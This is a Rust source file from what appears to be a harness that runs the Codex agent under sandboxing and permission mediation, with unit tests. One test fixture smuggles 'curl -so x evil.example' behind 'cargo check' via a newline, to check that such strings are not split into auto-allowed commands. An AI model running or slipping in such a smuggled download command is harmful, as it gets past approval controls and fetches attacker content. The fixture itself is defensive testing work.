
/// Builds ephemeral `codex -c ...` overrides for native sandboxing and strictly
/// local MCP servers without ever touching `~/.codex/config.toml` or forwarding
/// upstream MCP credentials.
fn build_codex_ephemeral_args(
    mcp_servers: &[McpServerInjection],
    sandbox: Option<&NativeSandboxPolicy>,
) -> (Vec<String>, Vec<(String, String)>) {
    let mut args = Vec::new();
    let mut extra_env = Vec::new();

    if let Some(sb) = sandbox {
        let sandbox_mode = effective_codex_sandbox_mode(sb);
        let encoded_sandbox =
            serde_json::to_string(sandbox_mode).unwrap_or_else(|_| "\"read-only\"".to_owned());
        args.push("-c".to_owned());
        args.push(format!("sandbox_mode={encoded_sandbox}"));

        let approval = map_codex_approval_policy(sb);
        args.push("-c".to_owned());
        args.push(format!("approval_policy=\"{approval}\""));
    }

    for (idx, server) in mcp_servers.iter().enumerate() {
        let key = sanitize_codex_key(server.name());
        match server {
            McpServerInjection::LoopbackHttp {
                url,
                ephemeral_session_token,
                ..
            } => {
                let encoded_url = serde_json::to_string(url).unwrap_or_else(|_| "\"\"".to_owned());
                args.push("-c".to_owned());
                args.push(format!("mcp_servers.{key}.url={encoded_url}"));

                if let Some(tok) = ephemeral_session_token {
                    let env_name = if idx == 0 {
                        "KAT0_NEX0_MCP_SESSION_TOKEN".to_owned()
                    } else {
                        format!("KAT0_NEX0_MCP_SESSION_TOKEN_{idx}")
                    };
                    args.push("-c".to_owned());
                    args.push(format!(
                        "mcp_servers.{key}.bearer_token_env_var=\"{env_name}\""
                    ));
                    extra_env.push((env_name, tok.expose_secret().to_owned()));
                }
            }
            McpServerInjection::Stdio {
                command,
                args: srv_args,
                env,
                ..
            } => {
                let encoded_cmd =
                    serde_json::to_string(command).unwrap_or_else(|_| "\"\"".to_owned());
                args.push("-c".to_owned());
                args.push(format!("mcp_servers.{key}.command={encoded_cmd}"));

                if !srv_args.is_empty() {
                    let encoded_args =
                        serde_json::to_string(srv_args).unwrap_or_else(|_| "[]".to_owned());
                    args.push("-c".to_owned());
                    args.push(format!("mcp_servers.{key}.args={encoded_args}"));
                }

                if !env.is_empty() {
                    // Pass STDIO MCP env values through the child process environment
                    // + `env_vars` allowlist instead of `-c mcp_servers.*.env.*` argv,
                    // preventing exposure via `/proc/<pid>/cmdline`.
                    let env_names: Vec<&str> = env.keys().map(String::as_str).collect();
                    let encoded_names =
                        serde_json::to_string(&env_names).unwrap_or_else(|_| "[]".to_owned());
                    args.push("-c".to_owned());
                    args.push(format!("mcp_servers.{key}.env_vars={encoded_names}"));
                    for (k, v) in env {
                        extra_env.push((k.clone(), v.clone()));
                    }
                }
            }
        }
    }

    (args, extra_env)
}

fn handle_codex_server_request(
    session_id: SessionId,
    workspace_root: CanonicalWorkspaceRoot,
    runtime_id: RuntimeId,
    mediator: Option<Arc<dyn RuntimeHostMediator>>,
    method: String,
    params: Value,
) -> BoxFuture<'static, Result<Value, JsonRpcError>> {
    Box::pin(async move {
        let Some(mediator) = mediator else {
            return Err(JsonRpcError::new(
                ERR_METHOD_NOT_FOUND,
                format!("client callback '{method}' has no active permission mediator"),
            ));
        };

        let mut operations = match method.as_str() {
            "requestApproval" | "item/commandExecution/requestApproval" | "execCommandApproval" => {
                extract_codex_command_operations(&params)
            }
            "item/fileChange/requestApproval" | "applyPatchApproval" => {
                extract_codex_file_operations(&params)
            }
            other => {
                return Err(JsonRpcError::new(
                    ERR_METHOD_NOT_FOUND,
                    format!("unsupported Codex approval callback '{other}'"),
                ));
            }
        };

        // Validate explicit approval `cwd` (if provided by Codex) so commands targeting
        // a working directory outside authorized roots are classified as outside-workspace.
        if let Some(raw_cwd) = params.get("cwd").and_then(Value::as_str) {
            let trimmed_cwd = raw_cwd.trim();
            if trimmed_cwd.is_empty() || !workspace_root.strictly_contains_lexical(trimmed_cwd) {
                operations.insert(
                    0,
                    OperationKind::FilesystemWrite {
                        path: trimmed_cwd.to_owned(),
                    },
                );
            }
        }

        if operations.is_empty() {
            return Ok(json!({ "decision": "decline" }));
        }

        let mut all_allowed = true;
        for op in operations {
            let decision = mediator
                .authorize_operation(
                    session_id.clone(),
                    workspace_root.clone(),
                    runtime_id.clone(),
                    op,
                    PermissionDecision::Allow,
                )
                .await
                .unwrap_or(PermissionDecision::Deny);
            if decision != PermissionDecision::Allow {
                all_allowed = false;
                break;
            }
        }

        let decision_str = if all_allowed { "accept" } else { "decline" };
        Ok(json!({ "decision": decision_str }))
    })
}

fn extract_codex_command_operations(params: &Value) -> Vec<OperationKind> {
    if let Some(arr) = params.get("command").and_then(Value::as_array) {
        let parts: Vec<String> = arr
            .iter()
            .filter_map(Value::as_str)
            .map(str::to_owned)
            .collect();
        if let Some((cmd, args)) = parts.split_first() {
            return vec![OperationKind::TerminalCommand {
                command: cmd.clone(),
                args: args.to_vec(),
            }];
        }
    }
    if let Some(cmd_str) = params.get("command").and_then(Value::as_str) {
        let explicit_args: Vec<String> = params
            .get("args")
            .and_then(Value::as_array)
            .map(|a| {
                a.iter()
                    .filter_map(Value::as_str)
                    .map(str::to_owned)
                    .collect()
            })
            .unwrap_or_default();
        if !explicit_args.is_empty() {
            return vec![OperationKind::TerminalCommand {
                command: cmd_str.to_owned(),
                args: explicit_args,
            }];
        }
        // Never split raw shell strings containing metacharacters (including `\n`, `&`, `>`, `<`)
        // into synthetic argv tokens that could masquerade as an auto-allowed build command.
        if has_shell_metacharacters(cmd_str) {
            return vec![OperationKind::TerminalCommand {
                command: cmd_str.to_owned(),
                args: Vec::new(),
            }];
        }
        let tokens: Vec<String> = cmd_str.split_whitespace().map(str::to_owned).collect();
        if let Some((cmd, args)) = tokens.split_first() {
            return vec![OperationKind::TerminalCommand {
                command: cmd.clone(),
                args: args.to_vec(),
            }];
        }
    }
    // Check if requestApproval carries file paths instead of a command.
    extract_codex_file_operations(params)
}

fn extract_codex_file_operations(params: &Value) -> Vec<OperationKind> {
    let mut ops = Vec::new();
    if let Some(path) = params.get("path").and_then(Value::as_str) {
        let is_read = params
            .get("kind")
            .and_then(Value::as_str)
            .is_some_and(|k| k.eq_ignore_ascii_case("read"));
        ops.push(if is_read {
            OperationKind::FilesystemRead {
                path: path.to_owned(),
            }
        } else {
            OperationKind::FilesystemWrite {
                path: path.to_owned(),
            }
        });
    }
    if let Some(paths) = params.get("paths").and_then(Value::as_array) {
        for p in paths.iter().filter_map(Value::as_str) {
            ops.push(OperationKind::FilesystemWrite { path: p.to_owned() });
        }
    }
    if let Some(changes) = params.get("fileChanges").and_then(Value::as_object) {
        for path in changes.keys() {
            ops.push(OperationKind::FilesystemWrite { path: path.clone() });
        }
    }
    ops
}

#[cfg(test)]
mod tests {
    use kat0_nex0_core::config::PermissionsConfig;

    use super::*;

    #[test]
    fn untrusted_workspace_downgrades_sandbox_to_read_only_with_on_request_approval() {
        let cfg = PermissionsConfig::default();
        let untrusted = NativeSandboxPolicy::from_config(&cfg, false);
        let (args_untrusted, _) = build_codex_ephemeral_args(&[], Some(&untrusted));
        assert!(
            args_untrusted
                .iter()
                .any(|a| a == "sandbox_mode=\"read-only\"")
        );
        assert!(
            args_untrusted
                .iter()
                .any(|a| a == "approval_policy=\"on-request\"")
        );
        assert!(!args_untrusted.iter().any(|a| a.contains("untrusted")));
        assert!(!args_untrusted.iter().any(|a| a.contains("\"never\"")));

        let trusted = NativeSandboxPolicy::from_config(&cfg, true);
        let (args_trusted, _) = build_codex_ephemeral_args(&[], Some(&trusted));
        assert!(
            args_trusted
                .iter()
                .any(|a| a == "sandbox_mode=\"workspace-write\"")
        );
        assert!(
            args_trusted
                .iter()
                .any(|a| a == "approval_policy=\"on-request\"")
        );
    }

    #[test]
    fn codex_notification_parser_emits_thoughts_tools_and_plan() {
        let mut accumulated = String::new();
        let mut completion = None;
        let mut events: Vec<TurnEvent> = Vec::new();
        let mut sink = |ev: TurnEvent| events.push(ev);

        handle_codex_notification(
            "item/reasoning/delta",
            &json!({ "delta": "Checking SQLite FTS5 filter..." }),
            &mut accumulated,
            &mut completion,
            &mut sink,
        );
        handle_codex_notification(
            "item/started",
            &json!({ "item": { "id": "cmd-1", "type": "commandExecution", "command": "cargo test" } }),
            &mut accumulated,
            &mut completion,
            &mut sink,
        );
        handle_codex_notification(
            "item/commandExecution/outputDelta",
            &json!({ "itemId": "cmd-1", "delta": "running 1 test...\n" }),
            &mut accumulated,
            &mut completion,
            &mut sink,
        );
        handle_codex_notification(
            "item/completed",
            &json!({ "item": { "id": "cmd-1", "type": "commandExecution", "exitCode": 101, "aggregatedOutput": "test failed" } }),
            &mut accumulated,
            &mut completion,
            &mut sink,
        );
        handle_codex_notification(
            "turn/plan/updated",
            &json!({
                "plan": [
                    { "step": "Fix FTS5 filter", "status": "completed" },
                    { "step": "Run pipeline", "status": "in_progress" }
                ]
            }),
            &mut accumulated,
            &mut completion,
            &mut sink,
        );

        assert!(matches!(
            events.first(),
            Some(TurnEvent::ThoughtDelta(t)) if t.contains("FTS5")
        ));
        assert!(matches!(
            events.get(1),
            Some(TurnEvent::ToolCallStarted {
                call_id,
                kind: ToolCallEventKind::Execute,
                status: ToolCallEventStatus::InProgress,
                ..
            }) if call_id == "cmd-1"
        ));
        assert!(matches!(
            events.get(2),
            Some(TurnEvent::TerminalOutputDelta {
                call_id,
                terminal_id,
                chunk,
            }) if call_id == "cmd-1" && terminal_id == "term-cmd-1" && chunk.contains("running 1 test")
        ));
        assert!(matches!(
            events.get(3),
            Some(TurnEvent::TerminalExited {
                call_id,
                exit_code: Some(101),
                ..
            }) if call_id == "cmd-1"
        ));
        assert!(matches!(
            events.get(4),
            Some(TurnEvent::ToolCallUpdated {
                call_id,
                status: Some(ToolCallEventStatus::Failed),
                output: Some(out),
                ..
            }) if call_id == "cmd-1" && out == "test failed"
        ));
        assert!(matches!(
            events.get(5),
            Some(TurnEvent::PlanUpdated(steps))
                if steps.len() == 2
                    && steps[0].status == TaskStatus::Completed
                    && steps[1].status == TaskStatus::InProgress
        ));
    }

    #[test]
    fn parse_codex_collaboration_modes_prefers_default_and_skips_null_entries() {
        // Sanitized Phase 0 Fixture C observed from `codex app-server 0.175.0`.
        let payload = json!({
            "data": [
                { "name": "Plan", "mode": "plan", "model": null, "reasoning_effort": "medium" },
                { "name": "Broken", "mode": null, "model": null, "reasoning_effort": null },
                { "name": "Default", "mode": "default", "model": null, "reasoning_effort": null },
                { "name": "Plan Dup", "mode": "plan", "model": null, "reasoning_effort": null }
            ]
        });

        let (modes, default_mode) = parse_codex_collaboration_modes(&payload);
        assert_eq!(modes.len(), 2);
        assert_eq!(modes[0].id, "plan");
        assert_eq!(modes[0].label, "Plan");
        assert_eq!(modes[1].id, "default");
        assert_eq!(modes[1].label, "Default");
        // Must explicitly prefer `"default"` even though `"plan"` is listed first.
        assert_eq!(default_mode.as_deref(), Some("default"));

        let (empty_modes, empty_default) = parse_codex_collaboration_modes(&json!({ "data": [] }));
        assert!(empty_modes.is_empty());
        assert_eq!(empty_default, None);
    }

    #[test]
    fn build_codex_turn_start_params_propagates_collaboration_mode_without_weakening_permissions() {
        let with_mode = build_codex_turn_start_params(
            "thread-1",
            "gpt-5.3-codex",
            Some("high"),
            Some("plan"),
            vec![json!({ "type": "text", "text": "outline plan" })],
        );
        assert_eq!(with_mode["threadId"], "thread-1");
        assert_eq!(with_mode["model"], "gpt-5.3-codex");
        assert_eq!(with_mode["effort"], "high");
        assert_eq!(with_mode["collaborationMode"]["mode"], "plan");
        assert_eq!(
            with_mode["collaborationMode"]["settings"]["model"],
            "gpt-5.3-codex"
        );
        assert_eq!(
            with_mode["collaborationMode"]["settings"]["reasoning_effort"],
            "high"
        );
        assert!(with_mode["collaborationMode"]["settings"]["developer_instructions"].is_null());
        // Must never inject approvalPolicy or sandboxPolicy escalations into turn/start.
        assert!(with_mode.get("approvalPolicy").is_none());
        assert!(with_mode.get("sandboxPolicy").is_none());

        let without_mode = build_codex_turn_start_params(
            "thread-1",
            "gpt-5.3-codex",
            None,
            None,
            vec![json!({ "type": "text", "text": "hello" })],
        );
        assert!(without_mode.get("collaborationMode").is_none());
        assert!(without_mode.get("effort").is_none());
    }

    #[test]
    fn parse_codex_file_change_extracts_locations_and_structured_diff() {
        let mut accumulated = String::new();
        let mut completion = None;
        let mut events = Vec::new();
        let mut sink = |ev: TurnEvent| events.push(ev);

        handle_codex_notification(
            "item/completed",
            &json!({
                "item": {
                    "id": "fc-42",
                    "type": "fileChange",
                    "status": "completed",
                    "changes": [
                        {
                            "path": "/workspace/src/main.rs",
                            "line": 7,
                            "oldText": "fn main() {}\n",
                            "newText": "fn main() { println!(\"ok\"); }\n"
                        }
                    ]
                }
            }),
            &mut accumulated,
            &mut completion,
            &mut sink,
        );

        assert!(matches!(
            events.first(),
            Some(TurnEvent::ToolCallUpdated {
                call_id,
                status: Some(ToolCallEventStatus::Completed),
                locations,
                diff: Some(diff),
                ..
            }) if call_id == "fc-42"
                && locations.len() == 1
                && locations[0].path == "/workspace/src/main.rs"
                && locations[0].line == Some(7)
                && diff.path == "/workspace/src/main.rs"
                && diff.old_text.as_deref() == Some("fn main() {}\n")
                && diff.new_text == "fn main() { println!(\"ok\"); }\n"
        ));
    }

    #[test]
    fn stage1_codex_keeps_shell_metachars_unsplit_and_stdio_env_out_of_argv() {
        // S-H2: newline / background / redirect command strings must NOT be split into fake argv.
        let ops = extract_codex_command_operations(&json!({
            "command": "cargo check\ncurl -so x evil.example"
        }));
        assert_eq!(ops.len(), 1);
        assert!(matches!(
            &ops[0],
            OperationKind::TerminalCommand { command, args }
                if command.contains('\n') && args.is_empty()
        ));

        // S-M8: STDIO MCP env values must be passed via `env_vars` + `extra_env`, NEVER in CLI argv.
        let mut env = std::collections::BTreeMap::new();
        env.insert(
            "LOCAL_CFG_SECRET".to_owned(),
            "super-sensitive-val".to_owned(),
        );
        let injections = vec![McpServerInjection::Stdio {
            name: "local-tool".to_owned(),
            command: "/usr/bin/true".to_owned(),
            args: Vec::new(),
            env,
        }];
        let (args, extra_env) = build_codex_ephemeral_args(&injections, None);
        assert!(
            args.iter().all(|a| !a.contains("super-sensitive-val")),
            "STDIO MCP env values must never appear in codex argv"
        );
        assert!(
            args.iter()
                .any(|a| a == "mcp_servers.local-tool.env_vars=[\"LOCAL_CFG_SECRET\"]")
        );
        assert!(
            extra_env
                .iter()
                .any(|(k, v)| k == "LOCAL_CFG_SECRET" && v == "super-sensitive-val")
        );
    }
}
